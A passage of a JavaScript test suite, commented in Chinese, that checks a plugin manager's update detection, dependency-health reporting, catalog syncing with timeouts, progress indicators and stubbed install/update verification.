        { name: 'dsh-b', version: '1.0.0', latestVersion: '3.0.0', hasUpdate: true, enabled: false, installSpec: '', source: 'market', description: '' },
      ],
    }
    const text = (node) => {
      const out = []
      const walk = (n) => {
        if (n === null || n === undefined || typeof n === 'boolean') return
        if (typeof n === 'string' || typeof n === 'number') { out.push(String(n)); return }
        if (Array.isArray(n)) { n.forEach(walk); return }
        if (n.children) n.children.forEach(walk)
      }
      walk(node)
      return out.join(' | ')
    }
    const updated = text(renderPanel('PluginManagerPanel', { snapshot: snap, initialTab: 'update' }))
    assert(updated.includes('一键更新 (1)'), '可更新栏要有「一键更新 (1)」（只算启用中的那条）')
    assert(updated.includes('检查更新'), '可更新栏要有「检查更新」')
    const allTab = text(renderPanel('PluginManagerPanel', { snapshot: snap, initialTab: 'all' }))
    // 只认按钮文案（一定带数量括号）；说明文字里也会提到「一键更新」三个字，不能一刀切
    assert(!allTab.includes('一键更新 ('), '其他栏不该出现一键更新按钮')
    results.push(['ok', '可更新栏：页签 id 一致，一键更新与检查更新都在', ''])
  }

  // 非注册表来源（git / tar / 本地）不能当成 npm 版本来更新
  {
    const os = await import('node:os')
    const path = await import('node:path')
    const home = fs.mkdtempSync(path.join(os.tmpdir(), 'src-'))
    const prof = path.join(home, 'profiles', 'p1')
    fs.mkdirSync(prof, { recursive: true })
    const mk = (name, version) => {
      const dir = path.join(prof, 'node_modules', name)
      fs.mkdirSync(dir, { recursive: true })
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name, version }))
    }
    for (const name of ['dsh-reg', 'dsh-git', 'dsh-local', 'dsh-tgz']) mk(name, '1.0.0')
    fs.writeFileSync(path.join(prof, 'package.json'), JSON.stringify({
      name: 'p1',
      dsh: { profile: { bundles: ['dsh-reg', 'dsh-git', 'dsh-local', 'dsh-tgz'] } },
      dependencies: { 'dsh-reg': '^1.0.0', 'dsh-git': 'github:someone/repo#v1', 'dsh-local': 'file:../../x', 'dsh-tgz': 'https://example.com/p.tgz' },
    }, null, 2))
    const pm = await import(new URL('../lib/plugin-manager.mjs', import.meta.url))
    const items = pm.listManaged(prof, {}).items
    const by = (name) => items.find((item) => item.name === name) || {}
    assertEqual(by('dsh-git').source, 'git', 'github: 装的要认成 git，而不是 npm')
    assertEqual(by('dsh-git').installKind, 'git', '要给出 installKind')
    assertEqual(by('dsh-git').hasUpdate, false, 'git 装的不能按市场版本标可更新')
    assertEqual(by('dsh-local').source, 'local', 'file: 装的仍算本地')
    assertEqual(by('dsh-tgz').installKind, 'archive', 'tar 包直链要认成 archive')
    assertEqual(by('dsh-tgz').hasUpdate, false, 'tar 包装的不能按市场版本标可更新')
    assertEqual(by('dsh-reg').installKind, '', '按版本装的没有 installKind')
    assertEqual(pm.updatableItems(items).length, 0, '这四种都不该被批量更新')
    fs.rmSync(home, { recursive: true, force: true })
    results.push(['ok', '来源判定：git / tar / 本地都不按 npm 版本来更', ''])
  }

  // 一键更新：npm registry 纠偏出的更新要能叠加到列表上，且 update-all 与 GET /plugins 共用同一份叠加
  {
    const pm = await import(new URL('../lib/plugin-manager.mjs', import.meta.url))
    const view = {
      items: [
        { name: 'dsh-enabled', version: '1.0.0', latestVersion: '', hasUpdate: false, staleVersion: false, enabled: true, isDirect: true, installSpec: '' },
        { name: 'dsh-disabled', version: '1.0.0', latestVersion: '', hasUpdate: false, staleVersion: false, enabled: false, isDirect: true, installSpec: '' },
        { name: 'dsh-current', version: '1.0.0', latestVersion: '', hasUpdate: false, staleVersion: false, enabled: true, isDirect: true, installSpec: '' },
      ],
      counts: { updatable: 0 },
    }
    const state = {
      checkedAt: '2026-12-15T00:00:00.000Z',
      updates: [
        { name: 'dsh-enabled', version: '1.0.0', latestVersion: '1.1.0', enabled: true, source: 'npm' },
        { name: 'dsh-disabled', version: '1.0.0', latestVersion: '1.1.0', enabled: false, source: 'npm' },
        { name: 'dsh-current', version: '1.0.0', latestVersion: '1.0.0', enabled: true, source: 'npm' },
      ],
    }
    pm.applyUpdateCheckOverlay(view, state)
    const by = (name) => view.items.find((item) => item.name === name)
    assertEqual(by('dsh-enabled').hasUpdate, true, 'npm 纠偏出的启用插件要标可更新')
    assertEqual(by('dsh-enabled').latestVersion, '1.1.0', '最新版本要取纠偏结果')
    assertEqual(by('dsh-current').hasUpdate, false, '同版本不算更新')
    assertEqual(view.lastCheckedAt, state.checkedAt, '要带上检查时间')
    assertEqual(pm.updatableItems(view.items).map((item) => item.name).join(','), 'dsh-enabled', '停用的不该进一键更新')
    const srv = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    assert(/applyUpdateCheckOverlay\(listManaged\(dir, config(?:, \{[^}]*\})?\), lastUpdateCheck\)\.items/.test(srv), 'update-all 要复用 lastUpdateCheck 叠加，不能只用 fresh listManaged')
    results.push(['ok', '一键更新选中 npm 纠偏出的更新（update-all 与列表共用叠加）', ''])
  }

  // 一键更新：只要「可更新栏里有能动的行」就必须出现，不能因为字段/缓存不同步而消失
  {
    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(cli.includes('const eligible = (item) => Boolean(item.hasUpdate) && item.enabled !== false && !item.installSpec'), '资格判定要收成一个函数')
    assert(cli.includes('for (const item of ordered.filter(eligible))'), '可见行里合格的也要进一键更新名单')
    assert(cli.includes('const bulkReady = [...byName.values()]'), '名单按名字去重')
    results.push(['ok', '一键更新：名单兜第二遍（按可见行），按钮不会凭空消失', ''])
  }

  // 前置依赖明细：宿主自带不误报，区分「没装」与「已装但版本不够高」，并按插件返回明细
  {
    const os = await import('node:os')
    const path = await import('node:path')
    const health = await import('../lib/plugin-health.mjs')
    const deps = await import('../lib/plugin-deps.mjs')
    const hostRow = health.analyzePeerDependencies({
      name: 'dsh-demo', dir: path.join(os.tmpdir(), 'no-such-plugin-dir'), pkg: { peerDependencies: { react: '^18.0.0', 'react-dom': '^18.0.0' } },
    }, { installed: [] })
    assertEqual(hostRow[0].status, 'host-provided', '宿主自带的 react 不算缺失')
    assertEqual(hostRow[1].status, 'host-provided', '宿主自带的 react-dom 不算缺失')

    const home = fs.mkdtempSync(path.join(os.tmpdir(), 'deps-'))
    const prof = path.join(home, 'profiles', 'p1')
    const mods = path.join(prof, 'node_modules')
    const writePkg = (name, pkg) => {
      const dir = path.join(mods, name)
      fs.mkdirSync(dir, { recursive: true })
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify(pkg, null, 2))
      return dir
    }
    writePkg('dsh-demo', {
      name: 'dsh-demo', version: '1.0.0', title: '演示插件', dsh: { bundle: true },
      peerDependencies: { 'left-pad': '^1.0.0', 'old-peer': '^2.0.0', react: '^18.0.0', 'opt-peer': '^1.0.0' },
      peerDependenciesMeta: { 'opt-peer': { optional: true } },
    })
    writePkg('old-peer', { name: 'old-peer', version: '1.0.0' })
    fs.writeFileSync(path.join(prof, 'package.json'), JSON.stringify({
      name: 'p1',
      dsh: { profile: { bundles: ['dsh-demo'] } },
      dependencies: { 'dsh-demo': '^1.0.0' },
    }, null, 2))
    const installed = (await import('../lib/profile.mjs')).listInstalled(prof)
    const plugin = installed.find((item) => item.name === 'dsh-demo')
    const rows = health.analyzePeerDependencies(plugin, { installed })
    const byPeer = new Map(rows.map((row) => [row.peer, row]))
    assertEqual(byPeer.get('left-pad').status, 'missing', '没装的必需前置是 missing')
    assertEqual(byPeer.get('old-peer').status, 'version-mismatch', '装了但版本低是 version-mismatch，不是 missing')
    assertEqual(byPeer.get('old-peer').installedVersion, '1.0.0', '要带上本机已装版本')
    assertEqual(byPeer.get('react').status, 'host-provided', '宿主自带前置不报缺失')
    assertEqual(byPeer.get('opt-peer').status, 'optional-missing', '可选前置单列，不算缺失')

    const view = health.inspectPluginHealth(plugin, { installed, dshVersion: '0.3.0-rc.2' })
    assert(view.issues.some((row) => row.code === 'peer-missing' && row.dependency && row.dependency.peer === 'left-pad'), '缺失依赖要带结构化 dependency，供弹窗使用')
    assert(view.issues.some((row) => row.code === 'peer-conflict' && row.dependency && row.dependency.peer === 'old-peer'), '版本不够高要单独报 peer-conflict')
    assert(!view.issues.some((row) => row.dependency && row.dependency.peer === 'react'), 'react 由宿主提供，不能再误报')

    const managed = [{ name: 'dsh-demo', title: '演示插件', isDirect: true }]
    const grouped = health.inspectAllPlugins(installed, managed, { installed, dshVersion: '0.3.0-rc.2' })
    assertEqual(grouped.healthGroups.length, 2, 'left-pad 和 old-peer 要分成两条同类型词条')
    assert(grouped.healthGroups.every((group) => Array.isArray(group.dependencies) && group.dependencies.length === 1), '每条词条都要保留对应插件与依赖明细')
    assert(grouped.healthGroups.some((group) => group.code === 'peer-missing' && group.dependencies[0].peer === 'left-pad'), '缺失词条能定位到具体前置')
    assert(grouped.healthGroups.some((group) => group.code === 'peer-conflict' && group.dependencies[0].peer === 'old-peer'), '版本冲突词条能定位到具体前置')

    const disabledRow = { name: 'dsh-demo', title: '演示插件', isDirect: true, enabled: false }
    const hidden = health.inspectAllPlugins(installed, [disabledRow], { installed, dshVersion: '0.3.0-rc.2' })
    assertEqual(hidden.healthGroups.length, 0, '已禁用插件不显示兼容/健康问题')
    assertEqual(disabledRow.issues.length, 0, '已禁用插件的 issues 要清空')
    assertEqual(disabledRow.health, 'ok', '已禁用插件健康状态不算异常')
    const serverSource = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    assert(serverSource.includes('if (body.enabled)') && serverSource.includes('health = { health: row.health'), '启用插件时要立刻重新检测健康问题')
    const cliSource = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(cliSource.includes('检测到兼容问题：'), '启用后若检测到问题要在提示里说明')

    const report = deps.inspectPeerNeeds(prof, { titles: { 'dsh-demo': '演示插件' } })
    assertEqual(report.plugins.length, 1, '按插件返回缺失明细')
    assertEqual(report.plugins[0].problems.map((row) => row.peer).sort().join(','), 'left-pad,old-peer', '详情里同时列出未安装与版本不足')
    assertEqual(report.plugins[0].optionalMissing.map((row) => row.peer).join(','), 'opt-peer', '可选缺失单独标注')
    assertEqual(report.plugins[0].hostProvidedCount, 1, '宿主自带数量要统计出来')
    assertEqual(report.totals.missing, 1, '未安装计数')
    assertEqual(report.totals.versionMismatch, 1, '版本不足计数')

    const meta = { versions: { '1.0.0': {}, '1.2.0': {}, '1.5.0': {}, '2.0.0-beta.1': {} } }
    assertEqual(deps.choosePeerVersion(meta, ['^1.0.0', '>=1.1.0']), '1.5.0', '多个插件的范围要合并后挑最高稳定版')
    fs.rmSync(home, { recursive: true, force: true })

    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    const srv = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    assert(cli.includes('查看详情'), '健康警告里要有「查看详情」入口')
    assert(cli.includes('插件问题详情'), '弹窗标题要改成「插件问题详情」')
    assert(cli.includes('立即禁用'), '每个问题插件右侧要有「立即禁用」按钮')
    assert(cli.includes('const depDisableLabel = depAllNames.length > 1 ? "全部禁用" : "禁用"'), '底部按钮要有「禁用 / 全部禁用」两种文案')
    assert(cli.includes('actionBtn(depBusy === "disable" ? "正在禁用…" : depDisableLabel'), '底部按钮要按问题插件数量切换文案并执行禁用')
    assert(!cli.includes('缺失前置依赖'), '弹窗里不应再有旧的「缺失前置依赖」说明文本')
    assert(!cli.includes('本机插件没有缺失或版本不足的前置依赖'), '弹窗里不应再显示旧的空状态说明')
    assert(!cli.includes('一键补齐已选'), '弹窗里不应再保留旧的勾选补齐界面')
    assert(cli.includes('/plugins/dependencies') && cli.includes('/plugins/toggle'), '界面要接上依赖明细与禁用接口')
    assert(srv.includes("route('/dsh-modpack-kit/api/plugins/dependencies'"), '服务端要有依赖明细接口')
    assert(srv.includes("route('/dsh-modpack-kit/api/plugins/fix-dependencies'"), '服务端要有一键补齐接口')
    results.push(['ok', '插件问题详情：按插件展示问题、立即禁用与底部禁用/全部禁用', ''])
  }

  // 悬浮窗：完成的不占「进行中」数字、不占顶端进度、跑完自动收成胶囊
  {
    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(cli.includes('const badge = running.length'), '胶囊数字只统计进行中的任务')
    assert(!cli.includes('Math.max(jobs.length'), '已完成的任务不能混进数字')
    assert(cli.includes('const current = running[0] || jobs.filter((job) => job.status === "paused")[0] || null'), '顶端只显示进行中/待决定的')
    assert(cli.includes(': (jobs.length ? "没有正在进行" : "还没有任务")'), '没有进行中时只说「没有正在进行」，不要括号说明')
    assert(cli.includes('if (prevLive.current > 0 && liveCount === 0) {'), '最后一个任务结束时自动收成胶囊')
    assert(cli.includes('job.status === "running" || job.status === "paused" ? h(ProgressBar'), '完成的记录不画进度条')
    assert(cli.includes('if (running.length === 0) { setOpen(false); setPinned(false) }'), '清空/删除后没有在跑的就把面板收起')
    results.push(['ok', '悬浮窗：完成的不算进行中、不占顶端、跑完自动收起', ''])
  }

  // 更新后按磁盘上的真实版本核对，并把成功的从可更新里摘掉
  {
    const pm = fs.readFileSync(new URL('../lib/plugin-manager.mjs', import.meta.url), 'utf8')
    const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(pm.includes('const verified = Boolean(installed) && (sourceSpec'), '要以装完的真实版本判定是否更新成功（没给目标版本时也必须真的变了）')
    assert(pm.includes('installed !== before || headAfter !== headBefore'), 'git/tar 来源要按 gitHead 或版本变化判成功')
    assert(pm.includes('changed: installed !== before'), '要记录版本是否真的变了')
    assert(pm.includes('const unverified = okRows.filter((row) => row.verified === false)'), '要单独统计版本没变的')
    assert(idx.includes('verifiedNames: (result.results || []).filter((row) => row.ok && row.verified)'), '任务结果要带「真更新了」的名字')
    assert(cli.includes('done.data.verifiedNames'), '界面要读这份名单')
    assert(cli.includes('仍留在可更新里'), '版本没变的要明确说还在可更新里')
    results.push(['ok', '更新：装完核对真实版本，成功的即时移出可更新', ''])
  }

  // 自动同步一次启动只做一次，之后手动才动
  {
    const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(idx.includes('const autoSyncDone = { catalog: false, market: false, updates: false }'), '要有「这次启动同步过没」的标记')
    assert(idx.includes("if (autoSyncDone.catalog) return Promise.resolve({ ok: false, skipped: true, reason: '本次启动已同步过目录' })"), '目录自动同步只做一次')
    assert(idx.includes("if (autoSyncDone.market) return Promise.resolve({ ok: false, skipped: true, reason: '本次启动已同步过整合包目录' })"), '整合包目录也一次')
    assert(idx.includes('if (auto && autoSyncDone.updates)'), '自动检查更新也只做一次')
    assert(!idx.includes('ensureCatalog(false).catch(() => {})'), '启动时不该自己去联网同步')
    assert(cli.includes('api("/plugins/check-updates", { auto: !manual })'), '前端要区分自动与手动')
    results.push(['ok', '同步目录：一次启动只自动同步一次，之后只认手动', ''])
  }

  // 可更新栏的三种情形：有能批量动的（有按钮）、只有停用/本地的（没按钮但有说明）、全更新完了（空栏）
  {
    const base = [
      { name: 'dsh-a', enabled: true, version: '1.0.0', hasUpdate: true, latestVersion: '2.0.0' },
      { name: 'dsh-b', enabled: false, version: '1.0.0', hasUpdate: true, latestVersion: '2.0.0' },
    ]
    const withAll = renderPanel('PluginManagerPanel', { snapshot: { ok: true, items: base, counts: { all: 2, enabled: 1, disabled: 1, updatable: 2 }, groups: [] }, initialTab: 'update' })
    assert(withAll.includes('一键更新 (1)'), '有能批量动的就要给一键更新，数量只算启用且按版本装的')
    // 停用的插件默认不更新，但「可更新」栏里必须还看得到它们（2026-12-07 主人明确要求）
    assert(withAll.includes('dsh-b'), '停用的可更新插件也要出现在可更新栏里，不能藏起来')
    assert(withAll.includes('不参与批量'), '停用的那行要标「不参与批量」，否则会被误以为藏了或以为一键更新会动它')
    assert(!withAll.includes('默认不参与一键更新'), '不额外显示说明性文本，只保留行内标签与按钮')
    const disabledOnlyText = renderPanel('PluginManagerPanel', { snapshot: { ok: true, items: [base[1]], counts: { all: 1, enabled: 0, disabled: 1, updatable: 1 }, groups: [] }, initialTab: 'update' })
    assert(disabledOnlyText.includes('dsh-b'), '只剩停用的可更新项时，列表里也要有它')
    assert(!disabledOnlyText.includes('这一栏有'), '只剩停用时不要额外显示说明文本')
    const onlySkipped = renderPanel('PluginManagerPanel', { snapshot: { ok: true, items: [base[1]], counts: { all: 1, enabled: 0, disabled: 1, updatable: 1 }, groups: [] }, initialTab: 'update' })
    assert(!onlySkipped.includes('一键更新 '), '全是停用的就不该出现一键更新')
    assert(!onlySkipped.includes('不在一键更新范围里'), '没有一键更新时不额外显示说明文本')
    const done = renderPanel('PluginManagerPanel', { snapshot: { ok: true, items: [{ name: 'dsh-a', enabled: true, version: '2.0.0', hasUpdate: false }], counts: { all: 1, enabled: 1, disabled: 0, updatable: 0 }, groups: [] }, initialTab: 'update' })
    assert(!done.includes('一键更新 '), '全部更新完（hasUpdate 都是 false）就不该再有按钮')
    assert(done.includes('可更新 (0)'), '更新完计数要回到 0')
    results.push(['ok', '可更新栏：能动的才给一键更新，停用的说明原因，更新完自动消失', ''])
  }

  // 更新完到底算不算「不再可更新」：拿假目录 + 真 listManaged 跑一遍
  {
    const { listManaged } = await import('../lib/plugin-manager.mjs')
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'mp-upd-'))
    const oldState = process.env.DSH_MODPACK_STATE_DIR
    process.env.DSH_MODPACK_STATE_DIR = tmp
    try {
      const profile = path.join(tmp, 'profiles', 'p1')
      const mods = path.join(profile, 'node_modules')
      fs.mkdirSync(path.join(mods, 'dsh-x'), { recursive: true })
      fs.writeFileSync(path.join(profile, 'package.json'), JSON.stringify({ name: 'p1', dsh: { profile: true, bundles: ['dsh-x'] }, dependencies: { 'dsh-x': '1.0.0' } }))
      const pkg = path.join(mods, 'dsh-x', 'package.json')
      fs.writeFileSync(pkg, JSON.stringify({ name: 'dsh-x', version: '1.0.0' }))
      fs.mkdirSync(path.join(tmp, 'catalog'), { recursive: true })
      fs.writeFileSync(path.join(tmp, 'catalog', 'market.json'), JSON.stringify({ builtAt: 'x', source: 'test', categories: [], plugins: [{ name: 'dsh-x', version: '2.0.0', title: 'X' }] }))
      const before = await listManaged(profile, {})
      const it1 = before.items.find((row) => row.name === 'dsh-x')
      assert(it1 && it1.hasUpdate === true && it1.latestVersion === '2.0.0', '装 1.0.0、目录有 2.0.0 就要算可更新')
      assert(before.counts.updatable === 1, '可更新计数跟着走')
      // 装完新版：改写 package.json 并把 node_modules 的 mtime 顶一下，绕开 5 秒缓存
      fs.writeFileSync(pkg, JSON.stringify({ name: 'dsh-x', version: '2.0.0' }))
      const later = new Date(Date.now() + 5000)
      fs.utimesSync(mods, later, later)
      const after = await listManaged(profile, {})
      const it2 = after.items.find((row) => row.name === 'dsh-x')
      assert(it2 && it2.hasUpdate === false, '装到 2.0.0 之后就不该再算可更新')
      assert(after.counts.updatable === 0, '可更新计数要回到 0')
      results.push(['ok', '更新完判定：装到最新版后 hasUpdate 归零、计数回 0（真读磁盘）', ''])
    } finally {
      if (oldState === undefined) delete process.env.DSH_MODPACK_STATE_DIR
      else process.env.DSH_MODPACK_STATE_DIR = oldState
      fs.rmSync(tmp, { recursive: true, force: true })
    }
  }

  // 检查更新是后台任务：接口立刻回 job，取消要当场停
  {
    const src = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    assert(src.includes("void (async () => {"), '检查更新要放后台跑，别再 await 在请求里')
    assert(src.includes("json(res, 200, { ok: true, job: publicJob(job), accepted: true, reused })"), '接口要立刻把任务回给前端（并告诉是不是复用了已有任务）')
    assert(src.includes("if (job.kind === 'update' && job.data === null)"), '只读任务取消要立刻生效')
    assert(src.includes("throw new JobCancelled('已取消')"), '同步中途被取消要能中断')
    results.push(['ok', '检查更新：后台任务 + 立刻取消（不再卡在 10%）', ''])
  }

  // 目录同步：几家源并行、每家 20 秒、.npmrc 里的镜像优先
  {
    const { registriesFor } = await import('../lib/registry.mjs')
    const list = registriesFor({})
    assert(Array.isArray(list) && list.length >= 1 && list.every((u) => /^https?:\/\//u.test(u)), 'registry 列表要是 http(s) 地址')
    const dup = registriesFor({ registries: ['https://registry.npmjs.org', 'https://registry.npmmirror.com'] })
    assert(new Set(dup).size === dup.length, '本机 .npmrc 的镜像不能和配置里重复')
    const src = fs.readFileSync(new URL('../lib/market-catalog.mjs', import.meta.url), 'utf8')
    assert(src.includes('const SOURCE_TIMEOUT_MS = 20000'), '目录源超时要收到 20 秒')
    assert(src.includes('Promise.any(attempts)'), '目录几家源要并行抢，不要串行等超时')
    assert(src.includes('const inflight = new Map()'), '同一份缓存只允许一个同步在跑（并发调用要共用）')
    assert(src.includes('controller.abort()'), '赢家定了或超时了，剩下的下载要能停掉')
    const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    assert(!idx.includes('job.pct = Math.min(88'), '不能再用线性加到 88 上限的写法（会卡 88%）')
    assert(idx.includes('startCreep({'), '同步这类没有分母的等待要用爬升器，永远在动')
    assert(idx.includes('await syncCatalog(config, { force: true })'), '截止时间归 syncCatalog 管，不要再套一层')
    assert(idx.includes('const stopCompare = startCreep({'), '比对阶段同样要用爬升器')
    assert(!/job\.pct = Math\.max\([^)]*88\)/u.test(idx), '不能再把进度直接顶到 88 然后停住')

    // —— 行为：真的跑一遍（注入 fetcher，不碰网络）——
    {
      const { syncCatalog, __syncInflight, readIndex, writeIndex, buildIndex } = await import('../lib/market-catalog.mjs')
      const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'dsh-sync-'))
      const oldState = process.env.DSH_MODPACK_STATE_DIR
      process.env.DSH_MODPACK_STATE_DIR = tmp
      const config = { ...DEFAULT_CONFIG }
      try {
        const payload = { plugins: [{ name: 'sync-test-a', metadata: { category: 'dev' } }, { name: 'sync-test-b' }] }

        // 1) 新鲜缓存 + 不 force：不该去下载
        writeIndex(config, buildIndex(payload, 'test'))
        let calls = 0
        const skipped = await syncCatalog(config, { fetcher: () => { calls += 1; return payload } })
        assertEqual(skipped.skipped, true, '缓存还新鲜时应该直接跳过')
        assertEqual(calls, 0, '跳过时不该发起下载')

        // 2) 并发调用共用同一次下载
        const slow = (source) => new Promise((resolve) => setTimeout(() => { calls += 1; resolve(payload) }, 40))
        const [r1, r2] = await Promise.all([
          syncCatalog(config, { force: true, fetcher: slow }),
          syncCatalog(config, { force: true, fetcher: slow }),
        ])
        assertEqual(r1.ok, true, '第一次同步要成功')
        assertEqual(r2.ok, true, '并发的那次也要拿到结果')
        assertEqual(calls, 1, '两次并发只能真正下载一次')
        assertEqual(r1.count, 2, '索引条数要对上')
        assertEqual(Boolean(r1.shared) || Boolean(r2.shared), true, '并发里的后到者要标成 shared')

        // 3) 超时：源一直不返回，deadline 到了就返回 timedOut，且不卡住
        const t0 = Date.now()
        const stuck = await syncCatalog(config, {
          force: true,
          deadlineMs: 80,
          fetcher: () => new Promise(() => {}),
        })
        const spent = Date.now() - t0
        assertEqual(stuck.ok, false, '全部源都卡住时要返回失败')
        assertEqual(stuck.timedOut, true, '要让调用方知道是「超时」，好用缓存继续')
        assert(spent < 2000, '截止时间到了就得返回，不能一直等（实际 ' + spent + 'ms）')
        assertEqual(__syncInflight(), 0, '结束后不能留下在途任务')

        // 4) 失败时报错要截断，不能把整个进度窗撑爆
        const bad = await syncCatalog(config, { force: true, fetcher: () => { throw new Error('x'.repeat(2000)) } })
        assertEqual(bad.ok, false, '全部源都失败时 ok 要 false')
        assert(bad.error.length <= 420, '报错串要截断（实际 ' + bad.error.length + '）')
        assert(bad.error.includes('cdn:'), '报错要带上是哪个源')

        // 5) 成功后会落盘，再读能读到
        const good = await syncCatalog(config, { force: true, fetcher: () => payload })
        assertEqual(good.ok, true, '正常源要成功')
        assertEqual(readIndex(config).count, 2, '落盘后的索引要能读回来')
      } finally {
        if (oldState === undefined) delete process.env.DSH_MODPACK_STATE_DIR
        else process.env.DSH_MODPACK_STATE_DIR = oldState
        try { fs.rmSync(tmp, { recursive: true, force: true }) } catch {}
      }
    }

  }

  // 进度工具：渐近爬升不停死、整体截止不无限等、任务结束自己收摊
  {
    const { creepFraction, startCreep, withDeadline } = await import('../lib/progress.mjs')
    assertEqual(creepFraction(0, { from: 10, to: 85 }), 10, '起点就是 from')
    let prev = -1
    let prevT = 0
    let prevRate = Infinity
    for (const t of [0, 500, 2000, 8000, 20000, 60000, 300000]) {
      const v = creepFraction(t, { from: 10, to: 85 })
      assert(v > prev, '进度要一直往上走（t=' + t + '）')
      if (prev >= 0 && t > prevT) {
        // 比「每秒涨多少」而不是「这一次涨多少」：采样间隔本来就不等长
        const rate = (v - prev) / ((t - prevT) / 1000)
        assert(rate <= prevRate + 0.02, '越接近上限涨得越慢（渐近），t=' + t)
        prevRate = rate
      }
      prev = v
      prevT = t
    }
    assert(prev < 85, '永远到不了上限，最后 100 由真实结果给')
    assert(creepFraction(60 * 60 * 1000, { from: 10, to: 85 }) < 85, '放一小时也不会越过上限')

    const job = { status: 'running', pct: 0, note: '' }
    const stop = startCreep({ job, from: 10, to: 85, intervalMs: 5, note: (s) => '已等 ' + s + ' 秒' })
    await new Promise((r) => setTimeout(r, 40))
    stop()
    assert(job.pct > 10 && job.pct < 85, '爬升器要在 from 与上限之间（实际 ' + job.pct + '）')
    assert(job.note.startsWith('已等'), '爬升器要能按秒写说明')

    const t0 = Date.now()
    const slow = await withDeadline(new Promise((r) => setTimeout(() => r('late'), 200)), 20, { onTimeout: () => 'fallback' })
    assertEqual(slow.timedOut, true, '超过截止时间要报超时')
    assertEqual(slow.value, 'fallback', '超时要能给出兜底值')
    assert(Date.now() - t0 < 150, '不能真的等到底层慢活干完')
    const fast = await withDeadline(Promise.resolve('ok'), 500)
    assertEqual(fast.timedOut, false, '没超时就是正常返回')
    assertEqual(fast.value, 'ok', '正常返回值要透传')
    results.push(['ok', '进度工具：渐近爬升 + 整体截止时间', ''])
  }

// —— 安装 / 更新 / 重装：用假 CLI 真跑一遍（不联网、不碰真 profile）——
{
  const { updatePlugins, reinstallPlugin, listManaged } = await import('../lib/plugin-manager.mjs')
  const stub = new URL('../dev/tools/cli-stub.cjs', import.meta.url)
  const mkProfile = (tag, version) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dshmp-install-' + tag + '-'))
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
      name: 'tmp-profile',
      dependencies: { 'dsh-x': '^' + version },
      dsh: { profile: { bundles: ['dsh-x'] } },
    }, null, 2))
    fs.mkdirSync(path.join(dir, 'node_modules', 'dsh-x'), { recursive: true })
    fs.writeFileSync(path.join(dir, 'node_modules', 'dsh-x', 'package.json'), JSON.stringify({ name: 'dsh-x', version }, null, 2))
    return dir
  }
  const readInstalled = (dir) => JSON.parse(fs.readFileSync(path.join(dir, 'node_modules', 'dsh-x', 'package.json'), 'utf8')).version
  const oldStub = process.env.DSH_MODPACK_CLI_STUB
  const oldMode = process.env.DSH_MODPACK_STUB_MODE
  process.env.DSH_MODPACK_CLI_STUB = fileURLToPath(stub)
  try {
    // ① CLI 真装了新版本：verified 必须是 true，磁盘版本要跟着变
    process.env.DSH_MODPACK_STUB_MODE = 'bump'
    const dirA = mkProfile('bump', '1.0.0')
    const upA = await updatePlugins({ profileDir: dirA, profile: 'tmp-a', config: {}, targets: [{ name: 'dsh-x', latestVersion: '2.0.0' }] })
    assert(upA.ok === true, '更新要报成功')
    assert(upA.results[0].verified === true, '版本真变了才算更新成功')
    assert(upA.results[0].installed === '2.0.0', '装完的版本要等于目标版本，实际 ' + upA.results[0].installed)
    assert(readInstalled(dirA) === '2.0.0', '磁盘上的版本要真的变')

    // ② CLI 说成功但版本没动（lockfile / 缓存挡住）：不能算成功
    process.env.DSH_MODPACK_STUB_MODE = 'same'
    const dirB = mkProfile('same', '1.0.0')
    const upB = await updatePlugins({ profileDir: dirB, profile: 'tmp-b', config: {}, targets: [{ name: 'dsh-x', latestVersion: '3.0.0' }] })
    assert(upB.results[0].verified === false, '版本没变要如实报「没变」')
    assert(upB.unverified === 1, '要统计出 1 个核验失败')
    assert(readInstalled(dirB) === '1.0.0', '版本没变时磁盘上就该是原版本')

    // ②b 「发布冷却」：第一次报 ERR_PNPM_NO_MATURE_MATCHING_VERSION，
    //     带 PNPM_CONFIG_MINIMUM_RELEASE_AGE=0 重试一次才装上（对齐插件市场）
    process.env.DSH_MODPACK_STUB_MODE = 'young'
    const dirB2 = mkProfile('young', '1.0.0')
    const upB2 = await updatePlugins({ profileDir: dirB2, profile: 'tmp-b2', config: {}, targets: [{ name: 'dsh-x', latestVersion: '2.0.0' }] })
    assert(upB2.ok === true, '关掉发布冷却重试后要成功')
    assert(upB2.results[0].releaseAgeOverride === true, '要记下这次用了关冷却的重试')
    assert(readInstalled(dirB2) === '2.0.0', '重试后磁盘版本要到 2.0.0，实际 ' + readInstalled(dirB2))

    // ②c 版本没换成的重试也要记账
    assert(upB.results[0].releaseAgeOverride === true, '「版本没变」也要走关冷却重试，并标记出来')

    // ②d 失败时要能把 profile 的 package.json 回滚（对齐插件市场的 restoreProfileManifest）：
    //    桩在「先写了一半依赖表、再失败」的情况下，我们的快照必须把它按回原样。
    process.env.DSH_MODPACK_STUB_MODE = 'fail'
    const dirR = mkProfile('rollback', '1.0.0')
    const manifestFile = path.join(dirR, 'package.json')
    const original = fs.readFileSync(manifestFile, 'utf8')
    fs.writeFileSync(manifestFile, JSON.stringify({ name: 'broken', dependencies: { 'dsh-x': '^9.9.9' } }, null, 2))
    const dirty = fs.readFileSync(manifestFile, 'utf8')
    const upR = await updatePlugins({ profileDir: dirR, profile: 'tmp-r', config: {}, targets: [{ name: 'dsh-x', latestVersion: '2.0.0' }] })
